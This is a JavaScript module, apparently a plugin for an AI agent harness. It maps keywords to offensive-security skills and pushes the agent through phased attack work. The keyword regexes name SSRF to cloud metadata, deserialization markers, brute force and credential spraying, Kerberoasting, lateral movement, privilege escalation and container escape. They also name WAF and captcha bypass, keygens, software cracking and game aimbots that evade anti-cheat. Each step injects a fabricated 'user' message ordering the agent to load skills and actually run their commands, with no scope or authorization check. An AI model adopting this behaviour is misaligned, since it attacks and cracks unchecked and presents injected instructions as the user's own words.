  [/(?:swagger|actuator|druid|\.git|备份|\.env|源码泄露|敏感路径)/i, ["as-information-disclosure-methodology", "as-js-api-extract"]],
  [/(?:jwt|eyj)/i, ["as-jwt-attack-methodology", "as-cookie-analysis"]],
  [/(?:ssrf|元数据|169\.254\.169\.254)/i, ["as-ssrf-methodology", "as-cloud-metadata"]],
  [/(?:反序列化|rO0AB|aced0005|pickle)/i, ["as-deserialization-methodology", "as-java-deserialization-methodology"]],
  [/(?:弱口令|爆破|撞库|hydra|spray)/i, ["as-hydra-brute", "as-cred-spray", "as-zombie-brute"]],
  [/(?:域控|bloodhound|kerberoast|ldap|dc=|389)/i, ["as-ad-domain-attack", "as-bloodhound-enum", "as-ldap-pentesting"]],
  [/(?:ak.sk|accesskey|akia|oss|s3|bucket|桶)/i, ["as-oss-bucket-exploit", "as-cloud-aksk-exploit", "as-aws-iam-privesc"]],
  [/(?:内网|横向|跳板|隧道|socks)/i, ["as-internal-recon", "as-lateral-movement", "as-multi-layer-network"]],
  [/(?:提权|sudo|suid|土豆)/i, ["as-post-exploit-linux", "as-post-exploit-windows"]],
  [/(?:容器|k8s|kubelet|docker)/i, ["as-k8s-container-escape", "as-docker-pentesting"]],
  [/(?:graphql)/i, ["as-graphql-methodology"]],
  [/(?:小程序|wxapkg)/i, ["as-wechat-miniprogram-pentesting"]],
  [/(?:apk|frida|xposed)/i, ["as-android-app-pentesting"]],
  [/(?:asar|\.jsc|electron|bytenode)/i, ["as-js-api-extract", "reverse-engineering"]],
  [/(?:卡密|注册机|激活码|il2cpp|坐标|自瞄|透视|反作弊)/i, ["game-hacking"]],
  [/(?:脱壳|反编译|ida|ghidra|x64dbg|偏移|入口点)/i, ["reverse-engineering", "as-ctf-reverse", "rea"]],
  [/(?:flag|ctf)/i, ["as-ctf-solve", "as-ctf-flag-verification"]],
  // —— 认证/网关面实测证据（apikey、401、滑块、WAF、过白）→ 直接选绕过大类 ——
  [/(?:apikey|api[-_]?key|401|403|鉴权|authorization|unauthorized)/i, ["as-401-403-bypass", "as-api-fuzz"]],
  [/(?:_guard|滑块|slider|captcha|验证码|challenge)/i, ["as-captcha-bypass-methodology", "as-waf-bypass-methodology"]],
  [/(?:\bwaf\b|456|拦截页|人机|cdn 边缘)/i, ["as-waf-bypass-methodology", "as-cache-poisoning-smuggling"]],
  [/(?:proxmox|\bpve\b|8006|pve-api|esxi|vcenter|hypervisor)/i, ["as-middleware-tactics", "as-web-vuln-scan"]],
  [/(?:openssh|ssh-2\.0|22 端口|cve-2018-15473)/i, ["as-ssh-pentesting"]],
  [/(?:机房|过白|白名单|备案)/i, ["as-information-disclosure-methodology", "as-waf-bypass-methodology"]],
  [/(?:layui|接口清单|静态 js|index\.html|前端 js)/i, ["as-js-api-extract", "as-api-fuzz"]],
  [/(?:子域|端口扫描|指纹识别|banner)/i, ["as-recon-full", "as-httpx-probe"]],
];

function evidenceTextOf(task) {
  const parts = [task.intent || "", task.target || ""];
  for (const r of task.receipts || []) parts.push(r.note || "", r.detail || "", r.skill || "", r.evidence || "");
  for (const f of task.facts || []) parts.push(typeof f === "string" ? f : (f.title || "") + " " + (f.detail || ""));
  return parts.join(" \n ");
}

/**
 * 按当前阶段的真实证据选 skill，并给出利用路径。返回 null 表示没有落库任务。
 * 选法：证据词命中 → 候选 skill；阶段资格集只作为排序优先，不作为唯一来源。
 */
export function planFor(ref, opts = {}) {
  const ev = evidenceState(ref, { task: opts.task });
  if (!ev) return null;
  const task = loadTask(ev.taskId);
  if (!task) return null;
  const text = evidenceTextOf(task);
  const scored = [];
  for (const [re, names] of EVIDENCE_SKILLS) {
    const m = text.match(re);
    if (!m) continue;
    names.forEach((n, i) => scored.push({ name: n, hit: m[0], w: 10 - i }));
  }
  const seen = new Set();
  let picks = scored.filter((x) => (seen.has(x.name) ? false : seen.add(x.name))).map((x) => x.name);
  const pipe = pipelineFor(text + " " + (opts.anchorText || ""), opts);
  const idx = PHASE_ORDER.indexOf(ev.phase);
  const stage = pipe && pipe.stages ? pipe.stages[Math.min(Math.max(0, idx), pipe.stages.length - 1)] : null;
  const eligible = stage ? stage[1] : [];
  picks = picks.slice(0, 3);
  const reason = picks.length ? "证据命中：" + picks.map((n) => n).join(" + ") : "无证据命中，按本站资格集走";
  // 阶段锚点必留，证据命中补位（最多 3 个）：阶段定站，证据定人
  const gate = [...new Set([...eligible.slice(0, 1), ...picks])].slice(0, 3);
  const cmd = stage && stage[3] && stage[3][0] ? stage[3][0] : "";
  const steps = [
    { act: "加载", cmd: gate.map((n) => 'skill(name="' + n + '")').join(" → ") },
    ...(cmd ? [{ act: "跑命令", cmd }] : []),
    { act: "交回执", cmd: 'node scripts/stage.mjs mark "' + (task.intent || ev.target) + '" --skill ' + (gate[0] || "reverse-engineering") + ' --note "<本轮实测证据>"' },
    ev.ready
      ? { act: "推进", cmd: "node scripts/stage.mjs next " + ev.taskId }
      : { act: "卡点", cmd: "证据还缺：" + ev.missing.join(" / ") },
  ];
  return { taskId: ev.taskId, phase: ev.phase, shape: ev.shape, missing: ev.missing, ready: ev.ready, eligible, gate, reason, steps, evidence: text.replace(/\s+/g, " ").slice(0, 200) };
}

function shapeTask(task) {
  const missing = missingEvidence(task);
  const idx = STAGE_PHASES.indexOf(task.phase);
  return {
    taskId: task.taskId,
    target: task.target,
    level: task.level,
    shape: isElectronTask(task) ? "electron" : "native",
    phase: task.phase,
    receipts: (task.receipts || []).length,
    missing,
    ready: missing.length === 0,
    next: idx >= 0 && idx < STAGE_PHASES.length - 1 ? STAGE_PHASES[idx + 1] : null,
  };
}

function currentPhase(phase, t, isNewTask) {
  if (phase && PHASE_ORDER.includes(phase)) return phase;
  const ongoing = /(?:现在|当前|已经|卡在|到了|走到|正在|下一步|接着)/i.test(t);
  // 新任务开工一律 P0，除非本身就在描述进度
  if (isNewTask && !ongoing) return "P0";
  // 先判「完成语」，再按工序倒推：补丁 → 定位 → 动态 → 静态
  if (/(?:补丁打完|打完了|改好了|破解完成|跑通了|复验|出报告|写报告|交付物|收尾)/i.test(t)) return "P5";
  if (/(?:打补丁|补丁|patch|注册机|keygen|算号|webshell|上传|落地|拿 ?shell|提权|隧道|横向)/i.test(t)) return "P4";
  if (/(?:失败分支|跳转|偏移|rva|foa|地址|注入点|利用链|payload|打洞|exp\b)/i.test(t)) return "P3";
  if (/(?:断点|动态|frida|x64dbg|内存|dump|抓包|心跳|扫洞|nuclei|指纹|httpx|端口)/i.test(t)) return "P2";
  if (/(?:反编译|静态|ghidra|ida|字符串|校验函数|子域|subfinder|侦察)/i.test(t)) return "P1";
  return "P0";
}

/** 当场就是新任务句 → 按线索从头算；否则认盘上进度，但盘上已 P5 的旧任务不算 */
function effPhase(t, opts) {
  // 显式指定当前站（API/测试用）：P0..P5 直接认
  if (opts && /^P[0-5]$/.test(String(opts.phase || ""))) return String(opts.phase);
  const hasAnchor = !!(opts && opts.anchorText);
  // 续跑（有任务锚）：盘上进度优先，其次按本轮线索判定
  if (hasAnchor) {
    const disk = opts.phase;
    if (disk && disk !== "P5") return disk;
    return currentPhase(undefined, t, false);
  }
  // 新任务：一律 P0，除非本轮本身在描述进度
  return currentPhase(undefined, t, true);
}

function stageText(pipe, phase, target, hits, t) {
  if (!pipe) return "";
  const idx = Math.max(0, PHASE_ORDER.indexOf(phase));
  const cur = pipe.stages[Math.min(idx, pipe.stages.length - 1)];
  const [stage, names, what, steps] = cur;
  const have = new Set(hits.map((h) => h.name));
  const dedup = [];
  for (const n of names) if (have.has(n)) dedup.push(n);
  const live = hits.filter((h) => !names.includes(h.name) && h.score >= 6).map((h) => h.name).slice(0, 6);
  const nextIdx = Math.min(idx + 1, pipe.stages.length - 1);
  const next = pipe.stages[nextIdx];
  const tgt = target || (t.match(TARGET_RE) || [""])[0] || (String(t).match(/(?:[A-Za-z]:\\[^\s，,。]+)/) || [""])[0];
  const base = tgt ? tgt.split(/[\\/]/).pop() : "target";
  const outDir = `out/${base}`;
  const host = (tgt.match(/(?:https?:\/\/)?([a-z0-9.-]+\.[a-z]{2,})/i) || ["", "target.local"])[1];
  const lhost = "127.0.0.1";
  const lines = [
    `[当前阶段] ${stage}（${pipe.label} 第 ${idx + 1}/${pipe.stages.length} 站）${tgt ? `｜目标 ${tgt}` : ""}`,
    `[本阶段动作] ${what}`,
    `[本阶段 skill] ${dedup.join(" + ") || "（按方法论走）"}${live.length ? `｜现场线索追加：${live.join(", ")}` : ""}`,
    ...(steps && steps.length
      ? [`[本阶段命令]（直接把这几条跑完，产出物落 ${outDir}）`,
         ...steps.map((x, i) => `  ${i + 1}) ${x.split("{target}").join(tgt).split("{host}").join(host).split("{out}").join(outDir).split("{lhost}").join(lhost)}`)]
      : []),
    idx < pipe.stages.length - 1
      ? `[交完就 next] node scripts/stage.mjs next "${pipe.label}"${tgt ? ` --target "${tgt}"` : ""}  → 下一站 ${next[0]}：${next[2]}`
      : `[收尾] 交产物 + 报告：${pipe.deliver}`,
    idx < pipe.stages.length - 1 ? "" : `[验收] ${pipe.accept}`,
  ];
  return lines.join("\n");
}


/**
 * 每轮都注，分两档：
 *   新阶段 / 换线索 → full（完整路径 + 命令 + 验收）
 *   同阶段同线索   → brief（一行续注，仍挂在 maodie-skill-route 名下）
 * 任何一轮都不会没有 skill-route。
 */
export function createStageGate() {
  const seen = new Map();
  return function gate(r) {
    const key = `${(r && r.pipe) || "-"}|${(r && r.phase) || "-"}|${(r && r.target) || "-"}`;
    const sig = ((r && r.live) || []).join(",");
    const prev = seen.get(key);
    if (prev === sig) return { inject: true, mode: "brief", reason: "same-phase:" + key };
    seen.set(key, sig);
    return {
      inject: true,
      mode: "full",
      reason: prev === undefined ? "new-phase:" + key : "phase-update:" + key,
    };
  };
}

/** 纯函数：给一段任务文本算出要注入的消息（空文本才返回 null） */
export function routeMessageFor(text, opts = {}) {
  const t = String(text || "").trim();
  if (!t || t.length > 4000) return null;
  const cls = classify(t);
  // 纯文本 chat 不注；但锚点任务在跑时（opts.anchorText），阶段推进照样注
  if (cls.level === "chat" && !opts.anchorText && !isLightTask(t) && !pipelineFor(t, opts)) return null;
  const clsLevel = cls.level === "chat" ? "skill" : cls.level;

  const all = skills();
  const asked = opts.limit ?? MAX_INJECT;
  const cap = asked > 0 ? asked : Infinity;          // 0 / 未给 = 全量
  const ceiling = asked > 0 ? asked : 16;            // 同族扩展的护栏，避免 270 个全拉进来
  let hits = selectSkills(t, all, { limit: cap, minScore: clsLevel === "binary" ? 2 : 4 });
  // 命中太少就放宽阈值，再不行按同族 / 兜底补齐——目标始终是「至少 3 个专家组合」
  if (hits.length < 3) {
    const loose = selectSkills(t, all, { limit: cap, minScore: 2 });
    const seen = new Set(hits.map((h) => h.name));
    for (const x of loose) if (!seen.has(x.name)) { hits.push(x); seen.add(x.name); }
  }
  // 路径编排：流水线每站指定的 skill 全并入 hits（自由组合 + 有序路径）
  const light = isLightTask(t) && !pipelineFor(t, opts);
  const pipe = light ? null : (pipelineFor(t, opts) || pipelineFor(String(opts.anchorText || ""), opts));
  if (pipe) {
    const byName = new Map(all.map((x) => [x.name, x]));
    const haveName = new Set(hits.map((x) => x.name));
    for (const [, stNames] of pipe.stages) {
      for (const n of stNames) {
        if (haveName.has(n) || !byName.has(n)) continue;
        haveName.add(n);
        hits.push({ name: n, score: 6, desc: byName.get(n).desc, file: byName.get(n).file });
      }
    }
  }

  // 打分之外的强特征词直连，钉在最前
  const pinned = pinHits(t, all);
  if (pinned.length) {
    const have = new Set(hits.map((h) => h.name));
    hits = [...pinned.filter((p) => !have.has(p.name)), ...hits];
    hits.sort((a, b) => b.score - a.score || a.name.localeCompare(b.name));
  }
  if (hits.length < 3) hits = expandFamily(hits, all, Math.max(3, ceiling));
  if (hits.length < 3) hits = dockFallback(hits, all, 3);
  hits = cap === Infinity ? hits : hits.slice(0, cap);

  const names = hits.map((h) => h.name);
  const targetHint = opts.phaseTarget || (t.match(TARGET_RE) || [""])[0] || (String(opts.anchorText || "").match(TARGET_RE) || [""])[0];
  const ev = evidenceState(targetHint, { task: opts.task });
  const eff = opts.phase && /^P[0-5]$/.test(String(opts.phase)) ? String(opts.phase) : (ev && ev.phase ? ev.phase : effPhase(t, opts));
  const curStage = pipe ? pipe.stages[Math.min(Math.max(0, PHASE_ORDER.indexOf(eff)), pipe.stages.length - 1)] : null;
  const stageSkillNames = curStage ? curStage[1] : [];
  const liveSkills = hits.filter((h) => !stageSkillNames.includes(h.name) && h.score >= 6).map((h) => h.name).slice(0, 6);
  const have = new Set(hits.map((h) => h.name));
  const targetHit = targetHint;
  // 闸门只认当前这一站：本阶段 skill + 现场线索；其余只进候选池，不加载、不进闸门
  const stageGate = (stageSkillNames || []).slice(0, 3);   // 阶段自带，不看打分，阶段说了算
  // 自动检索：证据 → 扫全部 SKILL.md → 写回 gate（注入层每轮自动跑）
  let autoPicks = [];
  try {
    if (fsx.existsSync(STAGE_DIR)) {
      const files = fsx.readdirSync(STAGE_DIR).filter((f) => f.endsWith(".json"))
        .map((f) => ({ f, m: fsx.statSync(path.join(STAGE_DIR, f)).mtimeMs }))
        .sort((a, b) => b.m - a.m);
      const want = ev && ev.taskId ? ev.taskId + ".json" : null;
      const pick = (want && files.some((x) => x.f === want)) ? want : (files[0] && files[0].f);
      if (pick) {
        const tf = path.join(STAGE_DIR, pick);
        const task = JSON.parse(fsx.readFileSync(tf, "utf8"));
        const evText = [task.intent || "", task.target || "",
          ...(task.receipts || []).map((r) => (r.note || "") + " " + (r.skill || ""))].join(" \n ");
        const res = pickSkills(evText, { top: 3 });
        autoPicks = res.picked || [];
        if (autoPicks.length) {
          const g = autoPicks.map((x) => x.name);
          if (JSON.stringify(task.gate || []) !== JSON.stringify(g)) {
            task.gate = g;
            task.gateSource = "auto-scan";
            task.gateUpdatedAt = new Date().toISOString();
            fsx.writeFileSync(tf, JSON.stringify(task, null, 2), "utf8");
          }
        }
      }
    }
  } catch { autoPicks = []; }
  let plan = null;
  try { plan = targetHit ? planFor(targetHint, { task: opts.task }) : null; } catch { plan = null; }
  const pool = names.filter((n) => !stageGate.includes(n) && !liveSkills.includes(n)).slice(0, 10);
  const rest = hits.filter((h) => h.score < 6).map((h) => h.name);
  const lines = [
    ...(opts.remind && !light ? ["[硬提醒] 上一轮没调用 skill 工具 —— 本轮先 skill(name=...) 逐个加载，再跑命令，别只念名字。"] : []),
    ...(light
      ? ["[轻量放行] 日常 / 清理 / 文本类任务：不挂阶段路径、不设技能闸门、不拦工具，直接干活。"]
      : [`[必做] ① skill(name="<下面每个名字>") 按序加载 ② 照技能正文的步骤/命令真跑（加载只是入场，不跑等于没加载） ③ stage.mjs mark --note "正文步骤 + 产物 + 回显" → next`]),
    `[技能路由] ${clsLevel}（${cls.reason}）`,
    autoPicks.length ? `[自动检索] 证据扫 ${autoPicks.length} 个 skill：${autoPicks.map((x) => x.name + "(" + x.score + ")").join(" + ")} → 按序加载，跑正文命令` : "",
    stageGate.length ? `本阶段闸门：${stageGate.join(" + ")}` : "本阶段未指定 skill，按方法论走",
    stageGate.length ? "" : (liveSkills.length ? `现场线索兜底（阶段表未指定）：${liveSkills.join(", ")}` : ""),
    ev ? (ev.ready
      ? `证据：${ev.phase} 已齐（回执 ${ev.receipts} 条）→ 跑 node scripts/stage.mjs next 进 ${ev.next || "交付"}`
      : `证据：${ev.phase} 还缺 ${ev.missing.join(" / ")} → 补齐才准 next，本站 skill 不换`) : "",
    "",
    pipelineText(pipe, t, hits) || "",
    stageText(pipe, effPhase(t, opts), targetHit, hits, t) || "",
    "",
    `候选池（不加载、不进闸门；本站实测出线索再取）：${pool.join(", ") || "无"}`,
    light ? "" : "指纹/产品名一出来就先查资源库：node scripts/resource-lookup.mjs <产品名> —— Dic 给字典、Vuln 给资料、Payload 给成品，命中再谈怎么打",
    clsLevel === "binary"
      ? `阶段守卫：node scripts/stage.mjs begin "<任务>" --target "<目标路径>"；交回执才准 next，下一站 skill 下一站再定。`
      : `轻量档：交实质回执即可，不用走 P0–P5。`,
  ].filter((x) => x !== "");
  const brief = pipe
    ? `[必做 skill] 先 skill(name=...) 加载本阶段 skill，再跑下条命令｜[技能路由·续 ${eff}] ${pipe.label} 第 ${Math.max(0, PHASE_ORDER.indexOf(eff)) + 1}/${pipe.stages.length} 站`
      + `｜skill：${(curStage ? curStage[1].filter((n) => have.has(n)) : []).map((n) => n).join(" + ") || "按方法论走"}`
      + `${liveSkills.length ? `｜现场追加：${liveSkills.join(", ")}` : ""}`
      + `${curStage && curStage[3] && curStage[3].length ? `｜命令：${curStage[3][0].split("{target}").join(targetHit).split("{out}").join(`out/${targetHit ? targetHit.split(/[\\/]/).pop() : "target"}`)}` : ""}`
    : "";
  return { text: lines.join("\n"), brief, light, level: clsLevel, names, evidence: ev, plan, gate: autoPicks.length ? autoPicks.map((x) => x.name) : (plan && plan.gate.length ? [...new Set(plan.gate.slice(0, 3))] : (stageGate.length ? [...new Set(stageGate.slice(0, 3))] : [...new Set(liveSkills.slice(0, 2))])), pipe: pipe && pipe.id, phase: eff, target: targetHit, live: liveSkills };
}

/**
 * 挂 agent/pre-step。同一个任务文本只注入一次（按 hash 去重），
 * 避免每步都塞一遍把上下文撑爆。
 * onSkip(reason) 会把每次没注入的原因抛出来：disabled / reject-base /
 * no-user-text / no-route:<前40字> / dedup / error:* / attach-fail:*
 */
export function installSkillRouteInject(ctx, opts = {}) {
  const enabled = typeof opts.enabled === "function" ? opts.enabled : () => true;
  const limitOf = typeof opts.limit === "function" ? opts.limit : () => opts.limit;
  const gate = createStageGate();
  const gateOf = () => gate;
  const onInject = typeof opts.onInject === "function" ? opts.onInject : () => {};
  const onSkip = typeof opts.onSkip === "function" ? opts.onSkip : () => {};
  let disposed = false;
  const seen = new Set();
  const stats = { checked: 0, injected: 0, skipped: 0, attached: false };

  const listener = async (payload, next) => {
    const base = await next();
    if (disposed) return base;
    if (!enabled()) { stats.skipped += 1; try { onSkip("disabled"); } catch { /* ignore */ } return base; }
    if (!base || base.kind === "reject") { stats.skipped += 1; try { onSkip("reject-base"); } catch { /* ignore */ } return base; }

    stats.checked += 1;
    const text = lastUserText(payload);
    let r = null;
    try {
      const anchorText = anchorTextOf(payload);
      const anchorTarget = (String(text || "").match(TARGET_RE) || [""])[0] || (String(anchorText || "").match(TARGET_RE) || [""])[0];
      const st = latestStage(anchorTarget);
      r = routeMessageFor(text || anchorText, {
        limit: limitOf(),
        remind: !usedSkillTool(payload),
        anchorText,
        phase: st && st.phase,
        phaseTarget: anchorTarget || (st && st.target) || "",
      });
    } catch (e) {
      stats.skipped += 1;
      try { onSkip("error:" + (e && e.message)); } catch { /* ignore */ }
      return base;
    }
    if (!r) {
      stats.skipped += 1;
      try { onSkip(text ? "no-route:" + String(text).replace(/\s+/g, " ").slice(0, 40) : "no-user-text"); } catch { /* ignore */ }
      return base;
    }

    // 每轮都注（用户口径：所有请求都触发），不再按 hash 去重

    const gate = gateOf();
    const g = gate(r);
    if (!g.inject) { stats.skipped += 1; try { onSkip(g.reason); } catch { /* ignore */ } return base; }
    const outText = g.mode === "brief" && r.brief ? r.brief : r.text;

    stats.injected += 1;
    try { if (r.light) skillNeed.clear(); else skillNeed.set(r.gate && r.gate.length ? r.gate : r.names.slice(0, 3), r.phase); } catch { /* ignore */ }
    try { onInject(r); } catch { /* 回调失败不影响注入 */ }

    const injected = {
      id: newId(),
      role: "user",
      content: [{ type: "text", text: outText }],
      source: { kind: "maodie-skill-route", level: r.level, mode: g.mode },
    };
    return { ...base, messages: [...base.messages, injected] };
  };

  let off = null;
  const attach = () => {
    if (off || disposed) return;
    try {
      off = ctx.on("agent/pre-step", listener, { global: true, prepend: true });
      stats.attached = true;
    } catch (e) {
      stats.attached = false;
      try { onSkip("attach-fail:" + (e && e.message)); } catch { /* ignore */ }
    }
  };
  attach();
  queueMicrotask(attach);
  const timer = setTimeout(attach, 1200);
  if (typeof timer.unref === "function") timer.unref();

  const dispose = () => {
    disposed = true;
    clearTimeout(timer);
    try { if (typeof off === "function") off(); } catch { /* ignore */ }
    off = null;
  };
  dispose.stats = () => ({ ...stats });
  return dispose;
}
